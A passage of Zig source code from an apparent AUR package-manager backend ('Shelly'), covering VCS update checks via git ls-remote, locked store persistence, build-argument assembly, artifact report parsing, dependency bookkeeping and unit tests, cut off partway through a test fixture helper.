        try file.lock(self.io(), .exclusive);
        return .{ .file = file, .io = self.io() };
    }

    /// Persist only the packages this instance intentionally changed, applied
    /// on top of the freshest on-disk store under an exclusive lock. Read-only
    /// managers (update checks) are not dirty and never write, so they cannot
    /// revert a concurrent upgrade's entries.
    fn saveVcsStore(self: *Self) !void {
        if (!self.vcs_store_dirty) return;
        var guard = try self.acquireVcsLock();
        defer guard.release();

        var merged = vcs.Store.init(self.allocator);
        defer merged.deinit();
        merged.loadFile(self.io(), self.vcs_store_path) catch {};

        var changes = self.vcs_changes.iterator();
        while (changes.next()) |entry| {
            switch (entry.value_ptr.*) {
                .upsert => try merged.set(entry.key_ptr.*, self.vcs_store.get(entry.key_ptr.*)),
                .remove => merged.remove(entry.key_ptr.*),
            }
        }
        const payload = try merged.serialize();
        defer self.allocator.free(payload);
        try caller_io.writeFile(self.allocator, self.io(), self.environ, self.vcs_store_path, payload);
        self.clearVcsChanges();
    }

    fn runAsInvokingUser(
        self: *Self,
        command_and_args: []const []const u8,
        working_directory: ?[]const u8,
        timeout_seconds: ?u32,
    ) !builder.ProcessResult {
        if (command_and_args.len == 0) return error.EmptyCommand;
        var command = try builder.invokingUserCommand(
            self.allocator,
            self.io(),
            self.environ,
            command_and_args[0],
            command_and_args[1..],
        );
        defer command.deinit(self.allocator);
        return builder.runWithEnvironment(self.allocator, self.io(), self.environ, command.asConst(), working_directory, timeout_seconds);
    }

    fn raisePackageProgress(
        self: *Self,
        event_type: events.EventType,
        package_name: []const u8,
        current: usize,
        total: usize,
        message: []const u8,
    ) void {
        self.raiseInfo(event_type, package_name, message, current, total);
    }

    fn availabilityFailureMessage(self: *Self, name: []const u8, err: anyerror) ![]u8 {
        var repository_match = false;
        if (err == error.AurPackageNotFound) {
            const name_z = try self.allocator.dupeSentinel(u8, name, 0);
            defer self.allocator.free(name_z);
            if (self.alpm.find_remote_satisfier_for_dependency_details(name_z)) |match| {
                repository_match = !match.via_provides and std.mem.eql(u8, match.real_name, name);
            } else |query_err| switch (query_err) {
                error.OutOfMemory, error.Cancelled => return query_err,
                else => {},
            }
        }
        return formatAvailabilityFailure(self.allocator, name, err, repository_match);
    }

    fn reportAvailabilityFailure(self: *Self, name: []const u8, err: anyerror) void {
        if (!isAvailabilityError(err)) return;
        const message = self.availabilityFailureMessage(name, err) catch return;
        defer self.allocator.free(message);
        self.reportAvailabilityFailureMessage(err, message);
    }

    fn reportAvailabilityFailureMessage(self: *Self, err: anyerror, message: []const u8) void {
        self.availability_error_generation +%= 1;
        if (self.dispatcher.operation) |operation| {
            operation.reportError(err, message, "preparation", null, false);
        } else {
            self.dispatcher.raiseError(.{ .message = message });
        }
    }

    fn raiseBuildLine(self: *Self, package_name: []const u8, line: []const u8, is_error: bool) void {
        self.raiseInfo(if (is_error) .aur_build_error else .aur_build_output, package_name, line, null, null);
    }

    fn raiseBestEffortFailure(self: *Self, package_name: []const u8, context: []const u8, err: anyerror) void {
        const message = std.fmt.allocPrint(self.allocator, "Could not complete optional AUR step {0f} for the requested package. {1s}\n\nTechnical details: {2s}", .{ diagnostics.safe(context), diagnostics.cause(err), @errorName(err) }) catch {
            self.raiseBuildLine(package_name, "Could not complete an optional AUR step.", true);
            return;
        };
        defer self.allocator.free(message);
        self.raiseBuildLine(package_name, message, true);
    }

    fn raiseInfo(
        self: *Self,
        event_type: events.EventType,
        package_name: ?[]const u8,
        message: []const u8,
        current: ?usize,
        total: ?usize,
    ) void {
        self.dispatcher.raiseInformational(.{
            .event_type = event_type,
            .message = message,
            .package_name = package_name,
            .current = current,
            .total = total,
        });
    }

    fn checkCancelled(self: *Self) error{Cancelled}!void {
        if (self.dispatcher.operation) |operation| try operation.checkCancelled();
        if (self.operation_context) |context| {
            if (context.isCancelled()) return error.Cancelled;
        }
    }
};

const OperationScope = struct {
    manager: *Manager,
    operation: ?operation_api.Operation = null,
    previous: ?*operation_api.Operation = null,
    previous_alpm: ?*operation_api.Operation = null,
    previous_rpc: ?*const operation_api.Operation = null,
    initial_alpm_error_generation: usize,
    initial_availability_error_generation: usize,
    initial_package_error_generation: usize,
    attached: bool = false,

    fn init(manager: *Manager, kind: operation_api.OperationKind, subject: ?[]const u8) OperationScope {
        var scope: OperationScope = .{
            .manager = manager,
            .previous = manager.dispatcher.operation,
            .previous_alpm = manager.alpm.dispatcher.operation,
            .previous_rpc = manager.aur_client.parent_operation,
            .initial_alpm_error_generation = manager.alpm.dispatcher.errorGeneration(),
            .initial_availability_error_generation = manager.availability_error_generation,
            .initial_package_error_generation = manager.package_error_generation,
        };
        if (scope.previous) |parent| {
            scope.operation = parent.child(.{ .backend = .aur, .kind = kind, .subject = subject });
        } else if (manager.operation_context) |context| {
            scope.operation = context.begin(.{ .backend = .aur, .kind = kind, .subject = subject });
        }
        return scope;
    }

    fn attach(self: *OperationScope) void {
        self.manager.operation_depth += 1;
        if (self.operation) |*operation| {
            self.manager.dispatcher.setOperation(operation);
            self.manager.alpm.dispatcher.setOperation(operation);
            self.manager.aur_client.setParentOperation(operation);
        }
        self.attached = true;
    }

    fn fail(self: *OperationScope) void {
        if (self.operation) |*operation| {
            if (!operation.isCancelled() and self.manager.availability_error_generation == self.initial_availability_error_generation and
                self.manager.package_error_generation == self.initial_package_error_generation)
            {
                if (self.manager.alpm.dispatcher.recoverableErrorContext()) |context| {
                    if (self.manager.alpm.dispatcher.errorGeneration() == self.initial_alpm_error_generation) {
                        operation.reportError(
                            error.AurOperationFailed,
                            context,
                            "aur",
                            null,
                            true,
                        );
                    }
                } else {
                    operation.reportError(
                        error.AurOperationFailed,
                        "Could not complete the package operation.",
                        "aur",
                        null,
                        false,
                    );
                }
            }
        }
        const status: operation_api.CompletionStatus = if (self.operation) |*operation|
            if (operation.isCancelled()) .cancelled else .failed
        else
            .failed;
        self.finish(status);
    }

    fn finish(self: *OperationScope, status: operation_api.CompletionStatus) void {
        if (self.operation) |*operation| operation.finish(status);
        if (self.attached) {
            self.manager.dispatcher.setOperation(self.previous);
            self.manager.alpm.dispatcher.setOperation(self.previous_alpm);
            self.manager.aur_client.setParentOperation(self.previous_rpc);
            self.attached = false;
            self.manager.operation_depth -= 1;
            if (self.manager.operation_depth == 0) self.manager.clearPackageBaseCache();
        }
    }
};

const max_concurrent_vcs_checks = 15;
const max_remote_sha_length = 128;

const RemoteSha = struct {
    bytes: [max_remote_sha_length]u8 = undefined,
    len: u8 = 0,

    fn fromSlice(value: []const u8) ?RemoteSha {
        if (value.len == 0 or value.len > max_remote_sha_length) return null;
        var result = RemoteSha{};
        @memcpy(result.bytes[0..value.len], value);
        result.len = @intCast(value.len);
        return result;
    }

    fn slice(self: *const RemoteSha) []const u8 {
        return self.bytes[0..self.len];
    }
};

fn installedVcsCommit(installed_version: []const u8) ?[]const u8 {
    const marker = std.mem.lastIndexOf(u8, installed_version, ".g") orelse return null;
    const start = marker + 2;
    var end = start;
    while (end < installed_version.len and std.ascii.isHex(installed_version[end])) : (end += 1) {}
    if (end - start < 7) return null;
    return installed_version[start..end];
}

fn firstSeenVcsNeedsUpdate(installed_version: []const u8, remote_shas: []const RemoteSha) bool {
    const installed_commit = installedVcsCommit(installed_version) orelse return false;
    var fetched_any = false;
    for (remote_shas) |*remote_sha| {
        const sha = remote_sha.slice();
        if (sha.len == 0) continue;
        fetched_any = true;
        if (sha.len >= installed_commit.len and
            std.ascii.eqlIgnoreCase(sha[0..installed_commit.len], installed_commit))
        {
            return false;
        }
    }
    return fetched_any;
}

const VcsCheckCandidate = struct {
    package_name: []const u8,
    installed_index: usize,
    entries: []const vcs.SourceEntry,
    owned_entries: ?[]vcs.SourceEntry,
    remote_shas: []RemoteSha,
    first_seen: bool,
    needs_update: bool = false,

    fn init(
        allocator: std.mem.Allocator,
        package_name: []const u8,
        installed_index: usize,
        entries: []const vcs.SourceEntry,
        owned_entries: ?[]vcs.SourceEntry,
    ) !VcsCheckCandidate {
        const remote_shas = try allocator.alloc(RemoteSha, entries.len);
        @memset(remote_shas, RemoteSha{});
        return .{
            .package_name = package_name,
            .installed_index = installed_index,
            .entries = entries,
            .owned_entries = owned_entries,
            .remote_shas = remote_shas,
            .first_seen = owned_entries != null,
        };
    }

    fn deinit(self: *VcsCheckCandidate, allocator: std.mem.Allocator) void {
        if (self.owned_entries) |entries| vcs.deinitEntries(allocator, entries);
        allocator.free(self.remote_shas);
        self.* = undefined;
    }
};

const VcsRemoteFetcher = struct {
    function: *const fn (
        data: ?*anyopaque,
        io: std.Io,
        environ: std.process.Environ,
        url: []const u8,
        branch: []const u8,
    ) anyerror!?RemoteSha,
    data: ?*anyopaque = null,
};

fn fetchRemoteSha(
    _: ?*anyopaque,
    io: std.Io,
    environ: std.process.Environ,
    url: []const u8,
    branch: []const u8,
) !?RemoteSha {
    var arena = std.heap.ArenaAllocator.init(std.heap.page_allocator);
    defer arena.deinit();
    const allocator = arena.allocator();
    var args: std.ArrayList([]const u8) = .empty;
    try args.appendSlice(allocator, &.{ "git", "ls-remote", url });
    if (branch.len != 0) try args.append(allocator, branch);
    const result = try builder.runWithEnvironment(allocator, io, environ, args.items, null, 15);
    if (result.exit_code != 0) return null;
    const line_end = std.mem.indexOfScalar(u8, result.stdout, '\n') orelse result.stdout.len;
    const line = result.stdout[0..line_end];
    const tab = std.mem.indexOfScalar(u8, line, '\t') orelse return null;
    return RemoteSha.fromSlice(std.mem.trim(u8, line[0..tab], " \t\r"));
}

fn runVcsCheck(
    io: std.Io,
    environ: std.process.Environ,
    candidate: *VcsCheckCandidate,
    fetcher: VcsRemoteFetcher,
) void {
    for (candidate.entries, candidate.remote_shas) |entry, *remote_sha| {
        const fetched = fetcher.function(fetcher.data, io, environ, entry.url, entry.branch) catch continue;
        remote_sha.* = fetched orelse continue;
        if (!candidate.first_seen and entry.commit_sha.len != 0 and
            !std.mem.eql(u8, remote_sha.slice(), entry.commit_sha))
        {
            candidate.needs_update = true;
        }
    }
}

fn backfillMissingVcsBaselines(store: *vcs.Store, candidate: *const VcsCheckCandidate) !bool {
    var changed = false;
    for (candidate.entries, candidate.remote_shas, 0..) |entry, *remote_sha, source_index| {
        const sha = remote_sha.slice();
        if (entry.commit_sha.len != 0 or sha.len == 0) continue;
        if (try store.setCommitSha(candidate.package_name, source_index, sha)) changed = true;
    }
    return changed;
}

fn runVcsChecksConcurrently(
    io: std.Io,
    environ: std.process.Environ,
    candidates: []VcsCheckCandidate,
    fetcher: VcsRemoteFetcher,
) void {
    const VcsFuture = std.Io.Future(void);
    var futures: [max_concurrent_vcs_checks]VcsFuture = undefined;
    var future_count: usize = 0;

    for (candidates) |*candidate| {
        if (future_count == futures.len) {
            for (futures[0..future_count]) |*future| future.await(io);
            future_count = 0;
        }
        const future = io.concurrent(runVcsCheck, .{ io, environ, candidate, fetcher }) catch {
            runVcsCheck(io, environ, candidate, fetcher);
            continue;
        };
        futures[future_count] = future;
        future_count += 1;
    }
    for (futures[0..future_count]) |*future| future.await(io);
}

const BuildStreamContext = struct {
    manager: *Manager,
    package_name: []const u8,
};

fn appendShellyBuildArguments(
    allocator: std.mem.Allocator,
    arguments: *std.ArrayList([]const u8),
    pkgbuild_path: []const u8,
    requested_names: []const []const u8,
    digest_hex: []const u8,
    no_check: bool,
    sign: bool,
    sign_key: ?[]const u8,
    historical: bool,
    isolated: bool,
) !void {
    try arguments.append(allocator, "build");
    if (isolated)
        try arguments.appendSlice(allocator, &.{ "--isolated", "--sync-deps" })
    else
        try arguments.append(allocator, "--coordinator-child");
    try arguments.appendSlice(allocator, &.{
        "--review-digest",
        digest_hex,
        "--no-confirm",
    });
    // Non-historical builds package every split member (makepkg semantics)
    // and select the requested artifacts afterwards; only historical subset
    // builds bind the child to the requested members.
    if (historical) {
        for (requested_names) |requested_name|
            try arguments.appendSlice(allocator, &.{ "--package", requested_name });
    }
    try arguments.append(allocator, if (no_check) "--no-check" else "--check");
    try arguments.append(allocator, if (sign) "--sign" else "--nosign");
    if (sign_key) |key|
        try arguments.appendSlice(allocator, &.{ "--key", key });
    if (historical) {
        try arguments.append(allocator, "--no-overwrite");
        try arguments.append(allocator, "--keep-workdirs");
    }
    try arguments.append(allocator, pkgbuild_path);
}

fn buildFailureReason(err: anyerror) []const u8 {
    return switch (err) {
        error.InvokingUserUnavailable => "Could not identify a regular user to run the build. Start Shelly from your regular user session and allow Shelly to request administrator privileges when needed.",
        error.ReviewedPkgbuildChanged, error.ReviewedCheckoutChanged => "The reviewed checkout or PKGBUILD inputs changed before the build started. Review the current checkout and source files again, then restart the build.",
        error.Cancelled => "Operation cancelled.",
        error.RequestedPackageNotBuilt => "The build did not produce every requested package from this package base. Check the package() functions and supported architectures in the build details.",
        else => "Could not build the requested package. See the build details for the failed stage and command output.",
    };
}

fn preparationFailureReason(err: anyerror) []const u8 {
    return switch (err) {
        error.ReviewedPkgbuildChanged, error.ReviewedCheckoutChanged => buildFailureReason(err),
        error.IsolatedAurDependencyUnsupported => diagnostics.cause(err),
        error.IgnoredDependency => "A required dependency is excluded by --ignore.",
        error.UnresolvedPkgbuildVariable => "Could not prepare the requested package because a PKGBUILD field contains an unresolved expression. Review the selected path and provide metadata Shelly can resolve.",
        error.MissingPackageName => "Could not prepare the requested package because its PKGBUILD does not declare a package name. Review pkgname in the PKGBUILD.",
        error.UnsupportedPackageArchitecture => "Could not build the requested package because its PKGBUILD does not support this system’s architecture. Select a package that supports this architecture.",
        error.MissingPkgbuildSourceFile => "Could not prepare the requested package because a local source is missing. Restore the source referenced by the selected path.",
        error.UnsafePkgbuildSourcePath => "Could not prepare the requested package because a local source is not a regular file inside the package directory. Review the source path in the PKGBUILD.",
        error.DownloadFailed => "Could not download the sources for the requested package.",
        else => "Could not prepare the requested package for building.",
    };
}

fn isAvailabilityError(err: anyerror) bool {
    return err == error.AurPackageNotFound or err == error.AurRpcLookupFailed;
}

fn formatAvailabilityFailure(allocator: std.mem.Allocator, name: []const u8, err: anyerror, repository_match: bool) ![]u8 {
    if (err == error.AurPackageNotFound) {
        if (repository_match) return std.fmt.allocPrint(
            allocator,
            "{s} is not available from the configured AUR service. It is available in a configured repository; use `shelly -Is {s}`.",
            .{ name, name },
        );
        return std.fmt.allocPrint(allocator, "{s} is not available from the configured AUR service. Check the package name or select another package source.", .{name});
    }
    return std.fmt.allocPrint(allocator, "Could not verify AUR availability for {s}. Check the configured AUR service and network connection, then retry.", .{name});
}

fn artifactPaths(
    allocator: std.mem.Allocator,
    artifacts: []const package_builder.BuildArtifact,
) ![][]const u8 {
    const paths = try allocator.alloc([]const u8, artifacts.len);
    for (artifacts, paths) |artifact, *path| path.* = artifact.path;
    return paths;
}

fn artifactsContain(artifacts: []const package_builder.BuildArtifact, package_name: []const u8) bool {
    for (artifacts) |artifact|
        if (std.mem.eql(u8, artifact.package_name, package_name)) return true;
    return false;
}

fn artifactsFromPaths(
    allocator: std.mem.Allocator,
    paths: []const []const u8,
    requested_names: []const []const u8,
) ![]package_builder.BuildArtifact {
    if (requested_names.len == 0) return error.MissingPackageName;
    const artifacts = try allocator.alloc(package_builder.BuildArtifact, paths.len);
    var initialized: usize = 0;
    errdefer {
        for (artifacts[0..initialized]) |artifact| artifact.deinit(allocator);
        allocator.free(artifacts);
    }
    for (paths, artifacts) |path, *artifact| {
        const package_name = packageNameForArtifact(path, requested_names) orelse requested_names[0];
        const owned_path = try allocator.dupeSentinel(u8, path, 0);
        errdefer allocator.free(owned_path);
        const owned_name = try allocator.dupe(u8, package_name);
        errdefer allocator.free(owned_name);
        artifact.* = .{
            .path = owned_path,
            .package_name = owned_name,
        };
        initialized += 1;
    }
    return artifacts;
}

/// parses the build child's `name \t path` lines and keeps requested members.
const artifact_report_prefix = "/tmp/shelly-aur-artifacts.";

fn isArtifactReportDirectory(path: []const u8) bool {
    if (!std.mem.startsWith(u8, path, artifact_report_prefix)) return false;
    const suffix = path[artifact_report_prefix.len..];
    if (suffix.len != 10) return false;
    for (suffix) |char| if (!std.ascii.isAlphanumeric(char)) return false;
    return true;
}

fn artifactsFromReport(
    allocator: std.mem.Allocator,
    contents: []const u8,
    requested_names: []const []const u8,
) ![]package_builder.BuildArtifact {
    var artifacts: std.ArrayList(package_builder.BuildArtifact) = .empty;
    errdefer {
        for (artifacts.items) |artifact| artifact.deinit(allocator);
        artifacts.deinit(allocator);
    }
    var lines = std.mem.splitScalar(u8, contents, '\n');
    while (lines.next()) |line| {
        if (line.len == 0) continue;
        const separator = std.mem.indexOfScalar(u8, line, '\t') orelse return error.InvalidArtifactReport;
        const package_name = line[0..separator];
        const path = line[separator + 1 ..];
        if (package_name.len == 0 or !std.fs.path.isAbsolute(path)) return error.InvalidArtifactReport;
        // the user-run build can rewrite the report.
        if (!builder.isBuiltPackageFileFor(std.fs.path.basename(path), package_name)) return error.InvalidArtifactReport;
        if (!containsConst(requested_names, package_name)) continue;
        const owned_path = try allocator.dupeSentinel(u8, path, 0);
        errdefer allocator.free(owned_path);
        const owned_name = try allocator.dupe(u8, package_name);
        errdefer allocator.free(owned_name);
        try artifacts.append(allocator, .{ .path = owned_path, .package_name = owned_name });
    }
    return artifacts.toOwnedSlice(allocator);
}

fn packageNameForArtifact(path: []const u8, requested_names: []const []const u8) ?[]const u8 {
    const file_name = std.fs.path.basename(path);
    for (requested_names) |name|
        if (builder.isBuiltPackageFileFor(file_name, name)) return name;
    return null;
}

test "AUR artifact labels use the exact package file name" {
    const names: []const []const u8 = &.{ "foo-bar", "foo-bar-1" };
    try std.testing.expectEqualStrings("foo-bar", packageNameForArtifact("/cache/foo-bar-1-1-any.pkg.tar.zst", names).?);
    try std.testing.expectEqualStrings("foo-bar-1", packageNameForArtifact("/cache/foo-bar-1-2-3-any.pkg.tar.zst", names).?);
    try std.testing.expect(packageNameForArtifact("/cache/foo-bar-debug-1-1-any.pkg.tar.zst", names) == null);
}

fn forwardBuildLine(data: ?*anyopaque, stream: builder.StreamKind, line: []const u8) void {
    const context: *BuildStreamContext = @ptrCast(@alignCast(data));
    context.manager.raiseBuildLine(context.package_name, line, stream == .stderr);
    if (stream == .stdout) if (builder.parseBuildProgress(line)) |progress| {
        context.manager.dispatcher.raiseProgress(.{
            .progress_type = .makepkg_build,
            .package_name = context.package_name,
            .percent = progress.percent,
            .message = progress.message,
        });
    };
}

test "AUR isolated arguments retain review and version policies without bypassing the coordinator" {
    var arguments: std.ArrayList([]const u8) = .empty;
    defer arguments.deinit(std.testing.allocator);
    try appendShellyBuildArguments(std.testing.allocator, &arguments, "/cache/demo/PKGBUILD", &.{ "demo", "demo-docs" }, "abababababababababababababababababababababababababababababababab", true, false, null, true, true);
    try std.testing.expect(containsConst(arguments.items, "--isolated"));
    try std.testing.expect(containsConst(arguments.items, "--sync-deps"));
    try std.testing.expect(!containsConst(arguments.items, "--coordinator-child"));
    try std.testing.expect(!containsConst(arguments.items, "--install"));
    try std.testing.expect(!containsConst(arguments.items, "--skip-source-pgp-verification"));
    try std.testing.expect(containsConst(arguments.items, "--review-digest"));
    try std.testing.expect(containsConst(arguments.items, "abababababababababababababababababababababababababababababababab"));
    try std.testing.expect(containsConst(arguments.items, "demo-docs"));
    try std.testing.expect(containsConst(arguments.items, "--no-check"));
    try std.testing.expect(containsConst(arguments.items, "--nosign"));
    try std.testing.expect(containsConst(arguments.items, "--no-overwrite"));
    try std.testing.expect(containsConst(arguments.items, "--keep-workdirs"));
}

test "coordinator child build arguments bind review package set and policies" {
    const digest = "5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a";
    const sign_key = "CE4814F7337B98A2527A32F8FCEBF9274CA93649";
    var upgrade: std.ArrayList([]const u8) = .empty;
    defer upgrade.deinit(std.testing.allocator);
    try appendShellyBuildArguments(
        std.testing.allocator,
        &upgrade,
        "/cache/demo/PKGBUILD",
        &.{ "demo", "demo-docs" },
        digest,
        false,
        true,
        sign_key,
        false,
        false,
    );
    const expected_upgrade = [_][]const u8{
        "build",
        "--coordinator-child",
        "--review-digest",
        digest,
        "--no-confirm",
        "--check",
        "--sign",
        "--key",
        sign_key,
        "/cache/demo/PKGBUILD",
    };
    try std.testing.expectEqual(expected_upgrade.len, upgrade.items.len);
    for (expected_upgrade, upgrade.items) |wanted, actual|
        try std.testing.expectEqualStrings(wanted, actual);
    // Non-historical builds package every split member; selection happens
    // after the build, so the child is not bound to a subset.
    try std.testing.expect(!containsConst(upgrade.items, "--package"));

    var historical: std.ArrayList([]const u8) = .empty;
    defer historical.deinit(std.testing.allocator);
    try appendShellyBuildArguments(
        std.testing.allocator,
        &historical,
        "/cache/demo/PKGBUILD",
        &.{"demo"},
        digest,
        true,
        false,
        null,
        true,
        false,
    );
    try std.testing.expect(containsConst(historical.items, "--no-overwrite"));
    try std.testing.expect(containsConst(historical.items, "--keep-workdirs"));
    // Historical subset builds still bind the child to the requested member.
    try std.testing.expect(containsConst(historical.items, "--package"));
    try std.testing.expect(containsConst(historical.items, "demo"));
    try std.testing.expect(containsConst(historical.items, "--nosign"));
    try std.testing.expect(!containsConst(historical.items, "--check"));
    try std.testing.expect(!containsConst(historical.items, "--sign"));
    try std.testing.expect(!containsConst(historical.items, "--key"));
    try std.testing.expect(!containsConst(upgrade.items, "--skip-source-pgp-verification"));
    try std.testing.expect(!containsConst(historical.items, "--skip-source-pgp-verification"));
    try std.testing.expectEqualStrings(
        "Could not identify a regular user to run the build. Start Shelly from your regular user session and allow Shelly to request administrator privileges when needed.",
        buildFailureReason(error.InvokingUserUnavailable),
    );
}

const PreparedInstall = struct {
    prepared: PreparedPackage,
    dependencies: DependencyCollection,
    requested_names: std.ArrayList([]u8) = .empty,
    selected_optional: ?[][]const u8 = null,

    fn addRequestedName(
        self: *PreparedInstall,
        allocator: std.mem.Allocator,
        package_name: []const u8,
    ) !void {
        for (self.requested_names.items) |existing|
            if (std.mem.eql(u8, existing, package_name)) return;
        const owned_name = try allocator.dupe(u8, package_name);
        self.requested_names.append(allocator, owned_name) catch |err| {
            allocator.free(owned_name);
            return err;
        };
    }

    fn deinit(self: *PreparedInstall, allocator: std.mem.Allocator) void {
        if (self.selected_optional) |selected| allocator.free(selected);
        for (self.requested_names.items) |name| allocator.free(name);
        self.requested_names.deinit(allocator);
        self.dependencies.deinit();
        self.prepared.deinit(allocator);
        self.* = undefined;
    }
};

const CollectedRepoDependency = struct {
    name: []u8,
    role: dependency_resolver.Role,
};

const CollectedAurDependency = struct {
    prepared: PreparedPackage,
    role: dependency_resolver.Role,
};

const DependencyCollection = struct {
    allocator: std.mem.Allocator,
    repo: std.ArrayList(CollectedRepoDependency) = .empty,
    aur: std.ArrayList(CollectedAurDependency) = .empty,

    fn init(allocator: std.mem.Allocator) DependencyCollection {
        return .{ .allocator = allocator };
    }

    fn deinit(self: *DependencyCollection) void {
        for (self.repo.items) |dependency| self.allocator.free(dependency.name);
        self.repo.deinit(self.allocator);
        for (self.aur.items) |*dependency| dependency.prepared.deinit(self.allocator);
        self.aur.deinit(self.allocator);
    }

    fn addRepo(self: *DependencyCollection, name: []const u8, role: dependency_resolver.Role) !void {
        for (self.repo.items) |*dependency| {
            if (!std.mem.eql(u8, dependency.name, name)) continue;
            dependency.role = strongerDependencyRole(dependency.role, role);
            return;
        }
        try self.repo.append(self.allocator, .{
            .name = try self.allocator.dupe(u8, name),
            .role = role,
        });
    }

    fn addAur(
        self: *DependencyCollection,
        dependency: *PreparedPackage,
        role: dependency_resolver.Role,
    ) !void {
        for (self.aur.items) |*existing| {
            if (std.mem.eql(u8, existing.prepared.package_base, dependency.package_base) and
                std.mem.eql(u8, existing.prepared.target_commit, dependency.target_commit))
            {
                existing.role = strongerDependencyRole(existing.role, role);
                dependency.deinit(self.allocator);
                return;
            }
        }
        try self.aur.append(self.allocator, .{
            .prepared = dependency.*,
            .role = role,
        });
        dependency.* = undefined;
    }
};

const CloneIdentity = struct {
    package_base: []u8,
    package_names: [][]u8,

    fn init(allocator: std.mem.Allocator, package_base: []const u8, package_names: []const []u8) !CloneIdentity {
        const owned_base = try allocator.dupe(u8, package_base);
        errdefer allocator.free(owned_base);
        var owned_names: std.ArrayList([]u8) = .empty;
        errdefer {
            for (owned_names.items) |name| allocator.free(name);
            owned_names.deinit(allocator);
        }
        for (package_names) |name| try owned_names.append(allocator, try allocator.dupe(u8, name));
        return .{
            .package_base = owned_base,
            .package_names = try owned_names.toOwnedSlice(allocator),
        };
    }

    fn deinit(self: *CloneIdentity, allocator: std.mem.Allocator) void {
        allocator.free(self.package_base);
        for (self.package_names) |name| allocator.free(name);
        allocator.free(self.package_names);
        self.* = undefined;
    }
};

fn cloneIdentityMatches(package_base: []const u8, package_names: []const []const u8, installed_name: []const u8) bool {
    if (std.mem.eql(u8, package_base, installed_name)) return true;
    for (package_names) |name| if (std.mem.eql(u8, name, installed_name)) return true;
    return false;
}

fn resolveXdgHome(
    allocator: std.mem.Allocator,
    io: std.Io,
    environ: std.process.Environ,
    variable_name: []const u8,
    fallback_relative: []const u8,
) ![]u8 {
    if (environ.getPosix(variable_name)) |configured| {
        if (configured.len != 0 and std.fs.path.isAbsolute(configured)) return allocator.dupe(u8, configured);
    }
    const home = try builder.resolveInvokingUserHome(allocator, io, environ);
    defer allocator.free(home);
    return std.fs.path.join(allocator, &.{ home, fallback_relative });
}

/// Extracts the package base from a remote URL under `base`, stripping optional `.git`.
fn parseAurGitRemote(allocator: std.mem.Allocator, base: []const u8, remote: []const u8) !?[]u8 {
    const trimmed = std.mem.trim(u8, remote, " \t\r\n");
    if (base.len == 0 or trimmed.len <= base.len) return null;
    if (!std.mem.startsWith(u8, trimmed, base)) return null;
    var remainder = trimmed[base.len..];
    if (remainder[0] != '/') return null;
    remainder = std.mem.trim(u8, remainder, "/");
    if (std.mem.endsWith(u8, remainder, ".git")) remainder = remainder[0 .. remainder.len - 4];
    if (remainder.len == 0) return null;
    if (std.mem.indexOfScalar(u8, remainder, '/') != null) return null;
    return @as(?[]u8, try allocator.dupe(u8, remainder));
}

fn canSkipNeededBuild(prepared: *const PreparedPackage) bool {
    // pkgver() runs after source preparation. Neither RPC nor generated
    // SRCINFO can establish its eventual version before that work occurs.
    if (isVcsPackage(prepared.package_name) or prepared.info.dynamic_assignments.len > 0 or
        prepared.info.dynamic_source_assignments.len > 0) return false;
    if (prepared.info.execution) |execution| {
        for (execution.steps) |step| if (std.mem.eql(u8, step.name, "pkgver")) return false;
    }
    for (prepared.info.source orelse &.{}) |raw_source| {
        const source = if (std.mem.indexOf(u8, raw_source, "::")) |separator| raw_source[separator + 2 ..] else raw_source;
        for ([_][]const u8{ "git", "svn", "hg", "bzr", "darcs", "cvs" }) |protocol| {
            if (std.mem.startsWith(u8, source, protocol) and source.len > protocol.len and
                (source[protocol.len] == '+' or source[protocol.len] == ':')) return false;
        }
    }
    return true;
}

fn isVcsPackage(package_name: []const u8) bool {
    for ([_][]const u8{ "-git", "-svn", "-hg", "-bzr", "-darcs", "-cvs" }) |suffix|
        if (endsWithIgnoreCase(package_name, suffix)) return true;
    return false;
}

fn hasNoBinRemapSuffix(package_name: []const u8) bool {
    return endsWithIgnoreCase(package_name, "-bin") or isVcsPackage(package_name);
}

fn endsWithIgnoreCase(value: []const u8, suffix: []const u8) bool {
    return value.len >= suffix.len and std.ascii.eqlIgnoreCase(value[value.len - suffix.len ..], suffix);
}

fn containsUpdate(updates: []const models.Update, name: []const u8) bool {
    for (updates) |update| if (std.mem.eql(u8, update.name, name)) return true;
    return false;
}

fn findPackage(packages: []const models.Package, name: []const u8) ?*const models.Package {
    for (packages) |*package| if (std.mem.eql(u8, package.name, name)) return package;
    return null;
}

fn containsMutable(values: []const []u8, expected: []const u8) bool {
    for (values) |value| if (std.mem.eql(u8, value, expected)) return true;
    return false;
}

fn strongerDependencyRole(
    lhs: dependency_resolver.Role,
    rhs: dependency_resolver.Role,
) dependency_resolver.Role {
    if (lhs == .runtime or rhs == .runtime) return .runtime;
    if (lhs == .build or rhs == .build) return .build;
    return .check;
}

fn transactionRole(role: dependency_resolver.Role) operation_api.TransactionPackageRole {
    return switch (role) {
        .runtime => .runtime_dependency,
        .build => .build_dependency,
        .check => .check_dependency,
    };
}

fn appendTransactionPackage(
    packages: *std.ArrayList(operation_api.TransactionPackage),
    allocator: std.mem.Allocator,
    package: operation_api.TransactionPackage,
) !void {
    for (packages.items) |*existing| {
        if (existing.source != package.source or !std.mem.eql(u8, existing.name, package.name)) continue;
        if (transactionRolePriority(package.role) > transactionRolePriority(existing.role))
            existing.role = package.role;
        return;
    }
    try packages.append(allocator, package);
}

fn transactionRolePriority(role: operation_api.TransactionPackageRole) u8 {
    return switch (role) {
        .requested => 6,
        .runtime_dependency => 5,
        .optional_dependency => 4,
        .build_dependency => 3,
        .check_dependency => 2,
        .dependency => 1,
    };
}

fn containsConst(values: []const []const u8, expected: []const u8) bool {
    for (values) |value| if (std.mem.eql(u8, value, expected)) return true;
    return false;
}

fn runFixtureCommand(
    allocator: std.mem.Allocator,
    io: std.Io,
    argv: []const []const u8,
    working_directory: ?[]const u8,
) !void {
    var result = try builder.run(allocator, io, argv, working_directory, null);
    defer result.deinit(allocator);
    if (result.exit_code != 0) {
        std.debug.print("fixture command failed ({d}): {s}\n", .{ result.exit_code, result.stderr });
        return error.FixtureCommandFailed;
    }
}

fn writeFixtureFile(io: std.Io, path: []const u8, content: []const u8, executable: bool) !void {
    var file = try std.Io.Dir.cwd().createFile(io, path, .{
        .permissions = if (executable)
            @as(std.Io.File.Permissions, @fromBackingInt(@intCast(0o755)))
        else
            .default_file,
    });
    defer file.close(io);
    try file.writeStreamingAll(io, content);
}

fn createAurFixtureRepository(
    allocator: std.mem.Allocator,
    io: std.Io,
    remote_root: []const u8,
    package_name: []const u8,
